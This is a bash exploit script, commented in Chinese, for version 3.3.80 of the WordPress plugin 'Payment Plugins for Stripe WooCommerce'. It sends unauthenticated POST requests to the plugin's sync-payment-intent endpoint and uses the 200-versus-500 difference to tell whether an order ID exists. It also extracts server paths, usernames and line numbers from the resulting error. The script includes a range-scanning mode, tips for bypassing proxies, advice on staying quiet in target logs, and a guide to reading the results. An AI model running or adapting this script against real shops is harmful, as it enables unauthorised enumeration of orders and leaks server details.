#!/usr/bin/env bash
# =============================================================================
# Payment Plugins for Stripe WooCommerce（woo-stripe-payment）3.3.80
#   POST /wp-json/wc-stripe/v1/sync-payment-intent
#   免鉴权订单号存在性 oracle（200 / 500 二分）+ 未捕获 TypeError 路径泄露
#
# 根因（wordpress.org 官方 woo-stripe-payment.3.3.80 包，行号与线上回显逐行一致）：
#   includes/controllers/class-wc-stripe-controller-payment-intent.php:155-166
#     $order = wc_get_order( absint( $request->get_param('order_id') ) );
#     if ( ! $order ) { throw new Exception( __( 'Invalid order id provided', ... ) ); }   // → 200 业务错误
#     $intent = WC_Stripe_Gateway::load()->paymentIntents->retrieve(
#                   $order->get_meta( WC_Stripe_Constants::PAYMENT_INTENT_ID ) );           // meta 为空 → null
#     if ( ! hash_equals( $intent->client_secret, $request->get_param('client_secret') ) ) // :162 对 null 取属性
#         { throw ... }                                                                    // → 未捕获 TypeError 500
#   路由 permission_callback => '__return_true'：零 Cookie / 零 Nonce / 零 Token 即可打。
#   站点 WP_DEBUG_DISPLAY=on 时，500 响应体直出插件绝对路径（含真实系统用户名）、
#   精确源码行号与完整调用栈。
#
# 用法：
#   bash woo_stripe_sync_pi_orderid_oracle.sh https://<target>
#   bash woo_stripe_sync_pi_orderid_oracle.sh https://<target> 19804 20436
#   LO=20400 HI=20450 bash woo_stripe_sync_pi_orderid_oracle.sh https://<target> --scan
#
# 前置/注意：
#   · 必须直连源站 IPv4：curl -4 --noproxy '*'（经 mitm/HTTP 代理常被 TLS 掐断 → code=000）
#   · 串行 + 低频：打真实订单会真的抛 500，属目标日志噪声；一轮 5~10 发足够
#   · 本 oracle 只证明「订单号是否存在」，不返回任何订单字段，不能读单
# =============================================================================
set -u
T="${1:?usage: $0 https://<target> [order_id ...] | --scan}"; shift || true
T="${T%/}"
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/130.0.0.0 Safari/537.36'
EP="$T/wp-json/wc-stripe/v1/sync-payment-intent"

# ---------- 0) 校准：REST 根 + 命名空间可达 ----------
echo "== 0) REST 根校准"
curl -sk -4 --noproxy '*' -m 30 -A "$UA" -o /tmp/wcspi_root.json \
     -w '[root %{http_code}] [%{size_download}B]\n' "$T/wp-json/"
grep -o '"wc-stripe[^"]*"' /tmp/wcspi_root.json 2>/dev/null | sort -u | head
echo

probe() {  # $1 = order_id
  local id="$1" out code body
  out=$(curl -sk -4 --noproxy '*' -m 30 -A "$UA" \
        -H 'Content-Type: application/json' \
        -X POST "$EP" --data-binary "{\"order_id\":$id,\"client_secret\":\"x\"}" \
        -w $'\n%{http_code}')
  code=$(printf '%s' "$out" | tail -n1)
  body=$(printf '%s' "$out" | sed '$d')
  case "$code" in
    200) if printf '%s' "$body" | grep -q 'Invalid order id provided'; then
           printf '%-9s 200  ABSENT      order 不存在（干净业务错误）\n' "$id"
         else
           printf '%-9s 200  OTHER       %s\n' "$id" "$(printf '%s' "$body" | tr -d '\n' | head -c 200)"
         fi ;;
    500) if printf '%s' "$body" | grep -q 'hash_equals'; then
           printf '%-9s 500  EXISTS      hash_equals TypeError @class-wc-stripe-controller-payment-intent.php:162\n' "$id"
           printf '        leak: %s %s\n' \
             "$(printf '%s' "$body" | grep -oE '"file":"[^"]+"|"line":[0-9]+' | sort -u | tr '\n' ' ')" \
             "$(printf '%s' "$body" | grep -oE '/(home|var/www|www|data)/[A-Za-z0-9._/-]+' | sort -u | head -2 | tr '\n' ' ')"
         else
           printf '%-9s 500  ERR         %s\n' "$id" "$(printf '%s' "$body" | tr -d '\n' | head -c 200)"
         fi ;;
    401|403) printf '%-9s %s  FORBIDDEN   permission_callback 已收紧 / WAF 拦截\n' "$id" "$code" ;;
    404)     printf '%-9s 404  NO_ROUTE    插件未装、路由被禁或 REST 关了\n' "$id" ;;
    *)       printf '%-9s %s  OTHER       %s\n' "$id" "$code" "$(printf '%s' "$body" | tr -d '\n' | head -c 200)" ;;
  esac
}

if [ "${1:-}" = "--scan" ]; then
  LO="${LO:-1}"; HI="${HI:-50}"
  echo "== 扫描 order_id $LO..$HI（串行，间隔 1s）"
  for i in $(seq "$LO" "$HI"); do probe "$i"; sleep 1; done
  exit 0
fi

echo "== 1) 负样本基线（不存在的单号）"
probe 999999999
echo
echo "== 2) 待判单号"
if [ "$#" -gt 0 ]; then
  for id in "$@"; do probe "$id"; sleep 1; done
else
  probe 1; probe 2
fi

cat <<'EOF'

== 判读表 ==
200 + {"code":"payment-intent-error","message":"Invalid order id provided"} → 订单不存在（负样本）
500 + "hash_equals(): Argument #1 ($known_string) must be of type string, null given"
      + file 指向 wp-content/plugins/woo-stripe-payment/includes/controllers/
        class-wc-stripe-controller-payment-intent.php:162                  → 订单存在（正样本）+ 路径/行号泄露
500 + 只有 "There has been a critical error on this website." 无 file/line → 同一缺陷，但 WP_DEBUG_DISPLAY=off
401/403 rest_forbidden                                                     → 版本不同 / 已修（permission_callback 收紧）
404 rest_no_route                                                          → 插件未装或命名空间被裁
200 对所有 id 都返回同一 body                                               → oracle 不成立，本条作废
curl code=000 / TLS unexpected eof                                         → 走了代理，改 --noproxy '*' -4

== 常见坑 ==
· 用真实订单号必然 500：这是缺陷本身，但对目标日志是噪声，别批量扫；
  真要量级测绘，改用 WooCommerce Store API 的 403/404 oracle（副作用更小）
· client_secret 传什么值都一样，崩溃点在 retrieve() 返回 null 后的 hash_equals
· WP_DEBUG_DISPLAY=off 时 500 体被 WP 致命错误处理器接管只剩通用文案，
  存在性二分仍成立（200 vs 500），但拿不到绝对路径

== 版本对齐（可选，坐实根因与版本）==
curl -sL -o /tmp/wcspi.zip https://downloads.wordpress.org/plugin/woo-stripe-payment.3.3.80.zip
unzip -q -o /tmp/wcspi.zip -d /tmp/wcspi
sed -n '150,170p' /tmp/wcspi/woo-stripe-payment/includes/controllers/class-wc-stripe-controller-payment-intent.php
# 预期 :162 即 hash_equals( $intent->client_secret, ... ) 行，与线上 500 回显行号一致 → 版本坐实；
# 同目录 config/class-wc-stripe-controller.php 可见 permission_callback => '__return_true'
EOF